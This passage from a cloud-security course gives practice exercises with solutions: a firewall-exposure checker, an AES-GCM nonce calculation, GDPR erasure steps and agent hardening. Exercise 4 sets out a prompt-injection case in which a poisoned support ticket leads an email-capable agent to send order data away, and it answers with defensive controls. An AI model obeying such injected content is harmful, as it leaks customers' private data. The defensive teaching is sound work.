| Erasure in a lake | Subject key, row deletes then compaction, crypto-shredding for immutable copies, log the evidence |
| Exfiltration | Perimeter and egress allow-lists to prevent; baselines, audit logs and canary data to detect |
| AI agents | Least-privilege tools, guard tool calls in code, user-level retrieval filters, no pickle from unknown sources |

### Practice

::: try
**1. Interview task: spot the exposure.** A firewall review script must report every rule open to `0.0.0.0/0` that exposes SSH (22), RDP (3389) or PostgreSQL (5432), including through port ranges and "all ports". Write `exposed(rules)` and run it on four rules: web (443), dev (`8000-9000` and `22`), wide (`1-65535`), and office (source `203.0.113.0/24`, port 22). Explain why the office rule is not reported.
:::

?? A solution to 1

```python
def covers(spec, port):
    lo, _, hi = spec.partition("-")
    return int(lo) <= port <= int(hi or lo)
def exposed(rules, sensitive={22: "SSH", 3389: "RDP", 5432: "PostgreSQL"}):
    out = []
    for r in rules:
        if "0.0.0.0/0" not in r["source"]: continue
        for port, name in sensitive.items():
            if "all" in r["ports"] or any(covers(p, port) for p in r["ports"]):
                out.append((r["name"], name))
    return out
rules = [{"name": "web", "source": ["0.0.0.0/0"], "ports": ["443"]},
         {"name": "dev", "source": ["0.0.0.0/0"], "ports": ["8000-9000", "22"]},
         {"name": "wide", "source": ["0.0.0.0/0"], "ports": ["1-65535"]},
         {"name": "office", "source": ["203.0.113.0/24"], "ports": ["22"]}]
for hit in exposed(rules): print(hit)
# Output:
# ('dev', 'SSH')
# ('wide', 'SSH')
# ('wide', 'RDP')
# ('wide', 'PostgreSQL')
```

The `web` rule opens only 443, which is not in the sensitive list. The `office` rule is limited to a documentation-range office network, not the internet, so it is not an exposure to the world (you would still review that the range is correct). The key point is range expansion: `1-65535` covers all three sensitive ports.

::: try
**2. Calculation: how many messages per key?** With random 96-bit nonces and AES-GCM, about how many messages can one key encrypt before the chance of any repeated nonce reaches one in a billion? Use the birthday bound and compare with the NIST limit of 2 to the 32 messages. What design rule follows?
:::

?? Answer to 2
About 1.26 times 10 to the 10 (roughly 2 to the 33.6), from n close to the square root of 2 times 2 to the 96 times 1e-9. The 2 to the 32 limit has a collision chance of about 1.16e-10 in the same calculation, well under one in a billion, so the limit keeps a safety margin. The rule: keep messages per key low, which in practice means a fresh data key per object (envelope encryption) rather than one long-lived key for everything. (Computed with the formula from the encryption topic: `n = sqrt(2 * 2**96 * 1e-9)`.)

::: try
**3. Design: erasure request in a lake.** A customer invokes the right to erasure. Their `customer_id` appears in a BigQuery table, in Parquet files on Cloud Storage (append-only), in a feature store and in 35-day-old backups. Write the steps you would take and the evidence you would keep.
:::

?? A solution to 3
1. Confirm the requester's identity and the legal basis to delete (check retention duties such as tax records). 2. Use the data map to list every system holding the `customer_id`. 3. In BigQuery, run a `DELETE` for the id (and partitions that hold it). 4. For the Parquet lake, use a table format with row-level deletes and compact so old files are rewritten, or, if files are immutable and keyed per customer, destroy the customer's data key (crypto-shredding). 5. Remove rows from the feature store and downstream extracts. 6. For backups, record that they age out after 35 days and that any restore re-applies the erasure list. 7. Keep a ticket with the request, timestamps, systems cleaned and a reviewer sign-off, and reply to the customer within the legal deadline. The honest caveat to tell the customer or auditor is the backup window, which is why the retention period for backups matters.

::: try
**4. Interview task: secure a new agent.** A team builds an assistant that reads support tickets from a shared inbox, looks up orders in the warehouse and can email customers. Using the "private data, untrusted content, external communication" checklist, name the risks and five controls.
:::

?? Answer to 4
All three legs are present, so one poisoned ticket could make the agent read order data and email it away. Controls: (1) a dedicated service account with read access only to the order fields it needs, through an authorised view, not the whole warehouse; (2) email allowed only to the address on the ticket's verified customer record, enforced by a guard in code, not in the prompt; (3) human approval for any message containing more than a template's fields; (4) retrieval filtered by the requesting agent's queue and the customer's identity, with no free-form SQL; (5) logging of every tool call, alerts on denied calls, and regression tests with injected tickets in a test environment. Also mention rate limits and keeping secrets out of prompts.

### What comes next

You can now reason about cloud security as layers: the shared responsibility split, organisation policy, IAM, perimeters and audit logs; keys and secrets that stay out of code; misconfiguration scanning; and protection for the data itself through classification, warehouse policies, pipeline settings, privacy rules, exfiltration detection and AI-specific risks. The next section, **Security operations, incident response and ethical hacking**, turns from prevention to practice: how a security operations centre collects logs and raises alerts, how a team runs an incident from detection to lessons learned, and how authorised testers probe systems the way an attacker would, so that the controls you built here are proven to work and the gaps are found by friends first.
